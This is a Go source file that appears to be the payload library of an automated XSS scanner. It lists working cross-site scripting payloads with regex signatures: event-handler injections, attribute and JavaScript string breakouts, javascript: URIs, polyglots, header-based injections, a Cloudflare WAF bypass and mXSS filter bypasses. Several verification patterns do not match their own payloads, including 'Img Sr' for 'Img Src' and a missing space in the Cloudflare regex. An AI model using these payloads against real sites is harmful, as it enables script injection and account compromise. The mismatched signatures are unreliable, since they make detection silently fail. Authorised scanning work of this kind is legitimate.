// Package payloads holds the built-in multi-context XSS payload knowledge base.
package payloads

import (
	"regexp"
)

// PayloadData describes a single XSS payload with its verification signatures.
type PayloadData struct {
	Key            string
	Name           string
	Payload        string
	RegexPattern   string
	CheerioPattern string
	Regex          *regexp.Regexp
	CheerioRegex   *regexp.Regexp
	DialogType     string
	ExpectedValue  int
	CheckForMatch  int
}

type category struct {
	name     string
	payloads []*PayloadData
}

func newPayload(key, name, payload, regex, cheerio, dialogType string, expected, checkForMatch int) *PayloadData {
	return &PayloadData{
		Key: key, Name: name, Payload: payload,
		RegexPattern:   regex,
		CheerioPattern: cheerio,
		Regex:          mustCompile(regex),
		CheerioRegex:   mustCompile(cheerio),
		DialogType:     dialogType, ExpectedValue: expected, CheckForMatch: checkForMatch,
	}
}

func mustCompile(pattern string) *regexp.Regexp {
	return regexp.MustCompile("(?i)" + pattern)
}

var payloadCategories = []category{
	{
		name: "html",
		payloads: []*PayloadData{
			newPayload(
				"htmlBasicIMGSDQuote", "HTML Basic IMG Tag (Single + Double Quote)",
				"\"'><Img/Src/Onerror=alert`9`>",
				`^\"'><Img/Src/Onerror=alert`+"`9`"+`>$`,
				`^\"'><Img/Src/Onerror=alert`+"`9`"+`>$`,
				"alert", 9, 1,
			),
			newPayload(
				"htmlBasicSVGSDQuote", "HTML Basic SVG Tag (Single + Double Quote)",
				"\"'><Svg/Onload=alert`10`>",
				`^\"'><Svg/Onload=alert`+"`10`"+`>$`,
				`^\"'><Svg/Onload=alert`+"`10`"+`>$`,
				"alert", 10, 1,
			),
			newPayload(
				"htmlBasicSVGLessThan", "HTML SVG Injection via Less-Than",
				"><Svg/Onload=(alert)(60)>",
				`^><Svg/Onload=\(alert\)\(60\)>$`,
				`^><Svg/Onload=\(alert\)\(60\)>$`,
				"alert", 60, 1,
			),
			newPayload(
				"htmlBasicIMGLessThan", "HTML IMG Injection via Less-Than",
				"><Img/Src/Onerror=alert(4)>",
				`^><Img/Src/Onerror=alert\(4\)>$`,
				`^><Img/Src/Onerror=alert\(4\)>$`,
				"alert", 4, 1,
			),
			newPayload(
				"htmlScriptTag", "HTML Script Tag Injection",
				"<Script/X>confirm(0)</Script/X>",
				`^<Script/X>confirm\(0\)</Script/X>$`,
				`^<Script/X>confirm\(0\)</Script/X>$`,
				"confirm", 0, 1,
			),
		},
	},
	{
		name: "attribute",
		payloads: []*PayloadData{
			newPayload(
				"htmlAttrInputDQuote", "HTML Attribute Injection (Double Quote)",
				"\" AutoFocus OnFoCuS=(confirm)(8) ",
				`\(confirm\)\(8\)`, `\(confirm\)\(8\)`,
				"confirm", 8, 0,
			),
			newPayload(
				"htmlAttrInputSQuote", "HTML Attribute Injection (Single Quote)",
				"' AutoFocus OnFoCuS=(confirm)(2) ",
				`\(confirm\)\(2\)`, `\(confirm\)\(2\)`,
				"confirm", 2, 0,
			),
			newPayload(
				"htmlAttrInputSpaces", "HTML Attribute Injection (Space / Slash)",
				"/ AutoFocus OnFoCuS=(confirm)(5) ",
				`\(confirm\)\(5\)`, `\(confirm\)\(5\)`,
				"confirm", 5, 0,
			),
			newPayload(
				"htmlAttrInputMedia", "HTML Attribute Media",
				"\"'/ OnError=(confirm)(36) ",
				`\(confirm\)\(36\)`, `\(confirm\)\(36\)`,
				"confirm", 36, 0,
			),
		},
	},
	{
		name: "javascript",
		payloads: []*PayloadData{
			newPayload(
				"jsDQuoteInjection", "JavaScript Injection (Double Quote)",
				"\"-alert(9)-\"",
				`^\"-alert\(9\)-\"$`, `^\"-alert\(9\)-\"$`,
				"alert", 9, 0,
			),
			newPayload(
				"jsSQuoteInjection", "JavaScript Injection (Single Quote)",
				"'-alert(42)-'",
				`^'-alert\(42\)-'$`, `^'-alert\(42\)-'$`,
				"alert", 42, 0,
			),
			newPayload(
				"jsDQuoteBSInjection", "JavaScript Injection (Escaped Double Quote)",
				"\\\"-alert(5)//",
				`^\\?\"-alert\(5\)//$`, `^\\?\"-alert\(5\)//$`,
				"alert", 5, 0,
			),
			newPayload(
				"jsSQuoteBSInjection", "JavaScript Injection (Escaped Single Quote)",
				"\\'-alert(71)//",
				`^\\?'-alert\(71\)//$`, `^\\?'-alert\(71\)//$`,
				"alert", 71, 0,
			),
			newPayload(
				"jsExpressionInterpolation", "JavaScript Template Literal Injection",
				"${(alert)(10)}",
				`^\$\{\(alert\)\(10\)\}$`, `^\$\{\(alert\)\(10\)\}$`,
				"alert", 10, 0,
			),
			newPayload(
				"jsAlert", "Direct JavaScript Execution",
				"alert(66)",
				`^alert\(66\)$`, `^alert\(66\)$`,
				"alert", 66, 0,
			),
			newPayload(
				"jsDQuoteInjectionCloudFlareByp", "JavaScript Injection (Cloudflare WAF Bypass)",
				"\"- (alert)/**/(13)-\"",
				`^\"-\(alert\)/[*]{2}/\(13\)-\"$`, `^\"-\(alert\)/[*]{2}/\(13\)-\"$`,
				"alert", 13, 0,
			),
		},
	},
	{
		name: "url",
		payloads: []*PayloadData{
			newPayload(
				"htmlJSAnchor", "JavaScript URI Injection (Anchor)",
				"javascript:alert(21)",
				`^javascript:alert\(21\)$`, `^javascript:alert\(21\)$`,
				"alert", 21, 0,
			),
			newPayload(
				"htmlJSAnchorURLs", "JavaScript URI Obfuscation (Protocol Abuse)",
				"JaVaScRiPt://%0aalert(64)",
				`^JaVaScRiPt://%0aalert\(64\)$`, `^JaVaScRiPt://%0aalert\(64\)$`,
				"alert", 64, 0,
			),
		},
	},
	{
		name: "polyglot",
		payloads: []*PayloadData{
			newPayload(
				"Polyglot1", "XSS Polyglot Payload #1",
				"<\"/*'/*></Title/</Script/--><svg/**/; OnlOad=(alert)(12)//>",
				`^<\"/\*'/\*></Title/</Script/--><svg/\*\*/; OnlOad=\(alert\)\(12\)//>$`,
				`^<\"/\*'/\*></Title/</Script/--><svg/\*\*/; OnlOad=\(alert\)\(12\)//>$`,
				"alert", 12, 1,
			),
			newPayload(
				"Polyglot2", "XSS Polyglot Payload #2",
				"\"><'<Img/Src/Onerror=(alert)(88)>",
				`^\"><'<Img/Src/Onerror=\(alert\)\(88\)>$`,
				`^\"><'<Img/Src/Onerror=\(alert\)\(88\)>$`,
				"alert", 88, 1,
			),
			newPayload(
				"Polyglot3", "XSS Polyglot Payload #3",
				"';alert(0);//--><img src=x onerror=alert(0)>\"",
				`^';alert\(0\);//--><img src=x onerror=alert\(0\)>\"$`,
				`^';alert\(0\);//--><img src=x onerror=alert\(0\)>\"$`,
				"alert", 0, 1,
			),
			newPayload(
				"Polyglot4", "XSS Polyglot Payload #4",
				"</Textarea/NoScriPt/NoEmbEd/</StyLe/><svg onload=alert(2)>",
				`^</Textarea/NoScriPt/NoEmbEd/</StyLe/><svg onload=alert\(2\)>$`,
				`^</Textarea/NoScriPt/NoEmbEd/</StyLe/><svg onload=alert\(2\)>$`,
				"alert", 2, 1,
			),
			newPayload(
				"Polyglot5Mail", "XSS Polyglot (Email Context)",
				"\"'><Svg/Onload=(alert)(9)>\"@x.com",
				`^\"'><Svg/Onload=\(alert\)\(9\)>\"@x\.com$`,
				`^\"'><Svg/Onload=\(alert\)\(9\)>\"@x\.com$`,
				"alert", 9, 1,
			),
		},
	},
	{
		name: "path_based",
		payloads: []*PayloadData{
			newPayload(
				"pathBasedIMGTag", "Path-based IMG Tag (Single + Double Quote)",
				"\"'><Img Src Onerror=alert`7`>",
				"^\\\"'><Img Src Onerror=alert`7`>$",
				"^\\\"'><Img Sr Onerror=alert`7`>$",
				"alert", 7, 1,
			),
		},
	},
	{
		name: "header_based",
		payloads: []*PayloadData{
			newPayload(
				"headerBasedUserAgentIMGTag", "[Header-based] User-Agent IMG Tag (Single + Double Quote)",
				"Mozilla/5.0\"'><Img Src Onerror=alert`0`>",
				"^Mozilla/5.0\\\"'><Img Src Onerror=alert`0`>$",
				"^Mozilla/5.0\\\"'><Img Sr Onerror=alert`0`>$",
				"alert", 0, 1,
			),
			newPayload(
				"headerBasedCookieIMGTag", "[Header-based] Cookie IMG Tag (Single + Double Quote)",
				"lang=\"'><Img Src Onerror=alert`12`>",
				"^lang=\\\"'><Img Src Onerror=alert`12`>$",
				"^lang=\\\"'><Img Sr Onerror=alert`12`>$",
				"alert", 12, 1,
			),
			newPayload(
				"headerBasedHostIMGTag", "[Header-based] Host IMG Tag (Single + Double Quote)",
				"http://0/\"'><Img Src Onerror=alert`6`>",
				"^http://0/\\\"'><Img Src Onerror=alert`6`>$",
				"^http://0/\\\"'><Img Sr Onerror=alert`6`>$",
				"alert", 6, 1,
			),
			newPayload(
				"headerBasedHostScriptTag", "[Header-based] Host Script Tag Injection",
				"1.2.3.4/<Script/X>confirm(0)</Script/X>",
				`^1\.2\.3\.4/<Script/X>confirm\(0\)</Script/X>$`,
				`^1\.2\.3\.4/<Script/X>confirm\(0\)</Script/X>$`,
				"confirm", 0, 1,
			),
			newPayload(
				"headerBasedIMGLessThan", "[Header-based] HTML IMG Injection via Less-Than",
				"0.0.0.0,><Img/Src/Onerror=alert(4)>",
				`^0\.0\.0\.0,><Img/Src/Onerror=alert\(4\)>$`,
				`^0\.0\.0\.0,><Img/Src/Onerror=alert\(4\)>$`,
				"alert", 4, 1,
			),
		},
	},
	{
		name: "bypass",
		payloads: []*PayloadData{
			newPayload(
				"bypass_svg_animate", "SVG animate onbegin (bypass)",
				`<svg><animate onbegin=alert(1) attributeName=x dur=1s>`,
				`^<svg><animate onbegin=alert\(1\) attributename=x dur=1s>$`,
				`^<svg><animate onbegin=alert\(1\) attributename=x dur=1s>$`,
				"alert", 1, 1,
			),
			newPayload(
				"bypass_svg_discard", "SVG discard onbegin (bypass)",
				`<svg><discard onbegin=alert(1)></svg>`,
				`^<svg><discard onbegin=alert\(1\)></svg>$`,
				`^<svg><discard onbegin=alert\(1\)></svg>$`,
				"alert", 1, 1,
			),
			newPayload(
				"bypass_svg_set", "SVG set onbegin (bypass)",
				`<svg><set onbegin=alert(1) attributeName=x></svg>`,
				`^<svg><set onbegin=alert\(1\) attributename=x></svg>$`,
				`^<svg><set onbegin=alert\(1\) attributename=x></svg>$`,
				"alert", 1, 1,
			),
			newPayload(
				"bypass_css_animation", "CSS animation event (bypass)",
				`<style>@keyframes x{}</style><xss style="animation-name:x" onanimationstart="alert(1)"></xss>`,
				`onanimationstart="alert\(1\)"`,
				`onanimationstart="alert\(1\)"`,
				"alert", 1, 1,
			),
			newPayload(
				"bypass_iframe_srcdoc", "iframe srcdoc (bypass)",
				`<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>`,
				`srcdoc="&lt;script&gt;alert\(1\)&lt;/script&gt;"`,
				`srcdoc="&lt;script&gt;alert\(1\)&lt;/script&gt;"`,
				"alert", 1, 1,
			),
			newPayload(
				"bypass_details_ontoggle", "details ontoggle (bypass)",
				`<details open ontoggle=alert(1)>`,
				`^<details open ontoggle=alert\(1\)>$`,
				`^<details open ontoggle=alert\(1\)>$`,
				"alert", 1, 1,
			),
			newPayload(
				"bypass_marquee_onstart", "marquee onstart (bypass)",
				`<marquee onstart=alert(1)>`,
				`^<marquee onstart=alert\(1\)>$`,
				`^<marquee onstart=alert\(1\)>$`,
				"alert", 1, 1,
			),
			newPayload(
				"bypass_input_autofocus", "input autofocus onfocus (bypass)",
				`<input autofocus onfocus=alert(1)>`,
				`^<input autofocus onfocus=alert\(1\)>$`,
				`^<input autofocus onfocus=alert\(1\)>$`,
				"alert", 1, 1,
			),
			newPayload(
				"bypass_svg_script_entity", "SVG script with entity parens (bypass)",
				`<svg><script>alert&#40;1&#41;</script></svg>`,
				`^<svg><script>alert&#40;1&#41;</script></svg>$`,
				`^<svg><script>alert&#40;1&#41;</script></svg>$`,
				"alert", 1, 1,
			),
			newPayload(
				"bypass_js_unicode_escape", "JS unicode-escaped alert (bypass)",
				"<script>\\u0061lert(1)</script>",
				`<script>\\u0061lert\(1\)</script>`,
				`<script>\\u0061lert\(1\)</script>`,
				"alert", 1, 1,
			),
			newPayload(
				"bypass_afterscriptexecute", "onafterscriptexecute (Firefox bypass)",
				`<xss onafterscriptexecute=alert(1)><script>1</script>`,
				`onafterscriptexecute=alert\(1\)`,
				`onafterscriptexecute=alert\(1\)`,
				"alert", 1, 1,
			),
			newPayload(
				"bypass_video_source", "video source onerror (bypass)",
				`<video><source onerror=alert(1)>`,
				`^<video><source onerror=alert\(1\)>$`,
				`^<video><source onerror=alert\(1\)>$`,
				"alert", 1, 1,
			),
			newPayload(
				"bypass_audio_onerror", "audio onerror (bypass)",
				`<audio src=x onerror=alert(1)>`,
				`^<audio src=x onerror=alert\(1\)>$`,
				`^<audio src=x onerror=alert\(1\)>$`,
				"alert", 1, 1,
			),
			newPayload(
				"bypass_brutelogic_polyglot", "Brutelogic universal polyglot",
				"javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/\"/-/+/onmouseover=1/+/[*/[]/+alert(1)//'>",
				`<svg/onload=`,
				`<svg/onload=`,
				"alert", 1, 1,
			),
			newPayload(
				"bypass_sobky_polyglot", "0xsobky universal polyglot",
				"jaVasCript:/*-/*`/*\\`/*'/*\"/**/( /* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--></image>",
				`jaVasCript:`,
				`jaVasCript:`,
				"alert", 1, 1,
			),
			newPayload(
				"bypass_mxss_noscript", "mXSS via noscript (bypass)",
				`<noscript><p title="</noscript><img src=x onerror=alert(1)>">`,
				`</noscript><img src=x onerror=alert\(1\)>`,
				`</noscript><img src=x onerror=alert\(1\)>`,
				"alert", 1, 1,
			),
			newPayload(
				"bypass_mxss_style", "mXSS via style (bypass)",
				`<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">`,
				`</style><img src=1 onerror=alert\(1\)>`,
				`</style><img src=1 onerror=alert\(1\)>`,
				"alert", 1, 1,
			),
		},
	},
}

// PolyglotKeys lists polyglot payload keys in order.
var PolyglotKeys = []string{"Polyglot1", "Polyglot2", "Polyglot3", "Polyglot4", "Polyglot5Mail"}

// ContextMap lists, per injection context, the payload keys to test in order.
var ContextMap = map[string][]string{
	"html": {
		"htmlBasicIMGSDQuote", "htmlBasicSVGSDQuote", "htmlBasicSVGLessThan", "htmlBasicIMGLessThan",
		"htmlScriptTag", "Polyglot1", "Polyglot2", "Polyglot3", "Polyglot4", "Polyglot5Mail",
		"bypass_svg_animate", "bypass_svg_discard", "bypass_svg_set", "bypass_css_animation",
		"bypass_iframe_srcdoc", "bypass_details_ontoggle", "bypass_marquee_onstart",
		"bypass_input_autofocus", "bypass_svg_script_entity", "bypass_js_unicode_escape",
		"bypass_afterscriptexecute", "bypass_video_source", "bypass_audio_onerror",
		"bypass_brutelogic_polyglot", "bypass_sobky_polyglot", "bypass_mxss_noscript", "bypass_mxss_style",
	},
	"attribute": {
		"htmlAttrInputDQuote", "htmlAttrInputSQuote", "htmlAttrInputSpaces", "htmlAttrInputMedia",
		"htmlBasicIMGSDQuote", "htmlBasicSVGSDQuote", "htmlBasicSVGLessThan", "htmlBasicIMGLessThan",
		"htmlJSAnchor", "htmlJSAnchorURLs", "Polyglot1", "Polyglot2", "Polyglot3", "Polyglot4", "Polyglot5Mail",
	},
	"javascript": {
		"jsDQuoteInjection", "jsSQuoteInjection", "jsDQuoteBSInjection", "jsSQuoteBSInjection",
		"jsExpressionInterpolation", "jsAlert", "jsDQuoteInjectionCloudFlareByp",
		"htmlBasicIMGSDQuote", "htmlBasicSVGSDQuote", "htmlJSAnchor", "htmlJSAnchorURLs",
		"Polyglot1", "Polyglot2", "Polyglot3", "Polyglot4", "Polyglot5Mail",
	},
	"url": {
		"htmlJSAnchor", "htmlJSAnchorURLs", "htmlBasicIMGSDQuote", "htmlBasicSVGSDQuote",
		"jsAlert", "jsExpressionInterpolation", "Polyglot1", "Polyglot2", "Polyglot3", "Polyglot4", "Polyglot5Mail",
	},
	"dom_js_html": {
		"jsDQuoteInjection", "htmlBasicIMGSDQuote", "jsSQuoteInjection", "htmlBasicSVGSDQuote",
		"jsDQuoteBSInjection", "htmlJSAnchor", "jsSQuoteBSInjection", "htmlJSAnchorURLs",
		"jsExpressionInterpolation", "jsAlert", "jsDQuoteInjectionCloudFlareByp",
		"Polyglot1", "Polyglot2", "Polyglot3", "Polyglot4", "Polyglot5Mail",
	},
	"path_based": {
		"pathBasedIMGTag", "jsDQuoteInjection", "htmlScriptTag", "jsSQuoteInjection",
		"jsAlert", "htmlJSAnchor", "Polyglot1", "Polyglot2",
	},
	"fragment_based": {
		"htmlBasicIMGSDQuote", "jsDQuoteInjection", "htmlScriptTag", "jsSQuoteInjection",
		"Polyglot1", "Polyglot2",
	},
	"header_based_basic":     {"htmlBasicIMGSDQuote"},
	"header_based_useragent": {"headerBasedUserAgentIMGTag"},
	"header_based_cookie":    {"headerBasedCookieIMGTag"},
	"header_based_host":      {"headerBasedHostIMGTag", "headerBasedHostScriptTag", "headerBasedIMGLessThan"},
	"header_based_url":       {"headerBasedHostIMGTag", "headerBasedHostScriptTag", "headerBasedIMGLessThan"},
}

var payloadIndex = func() map[string]*PayloadData {
	idx := map[string]*PayloadData{}
	for _, cat := range payloadCategories {
		for _, p := range cat.payloads {
			idx[p.Key] = p
		}
	}
	return idx
}()

// GetPayloadData returns the payload definition for a key, or nil when unknown.
func GetPayloadData(payloadKey string) *PayloadData {
	return payloadIndex[payloadKey]
}

// AllPayloads returns every declared payload in declaration order (deduplicated by payload string).
func AllPayloads() []*PayloadData {
	seen := map[string]bool{}
	var result []*PayloadData
	for _, cat := range payloadCategories {
		for _, p := range cat.payloads {
			if seen[p.Payload] {
				continue
			}
			seen[p.Payload] = true
			result = append(result, p)
		}
	}
	return result
}

// MatchPatterns returns the payload's verification regexes with anchors stripped
// (matching XSSRush's detect_match behavior).
func (p *PayloadData) MatchPatterns() []*regexp.Regexp {
	patterns := []string{
		stripAnchors(p.RegexPattern),
		stripAnchors(p.CheerioPattern),
	}
	var out []*regexp.Regexp
	for _, pat := range patterns {
		if pat == "" {
			continue
		}
		out = append(out, regexp.MustCompile("(?i)"+pat))
	}
	return out
}

func stripAnchors(pattern string) string {
	if len(pattern) > 0 && pattern[0] == '^' {
		pattern = pattern[1:]
	}
	if len(pattern) > 0 && pattern[len(pattern)-1] == '$' {
		if len(pattern) < 2 || pattern[len(pattern)-2] != '\\' {
			pattern = pattern[:len(pattern)-1]
		}
	}
	return pattern
}

// CheckForMatchEnabled reports whether a payload participates in DOM-match mode.
func (p *PayloadData) CheckForMatchEnabled() bool {
	return p.CheckForMatch == 1
}
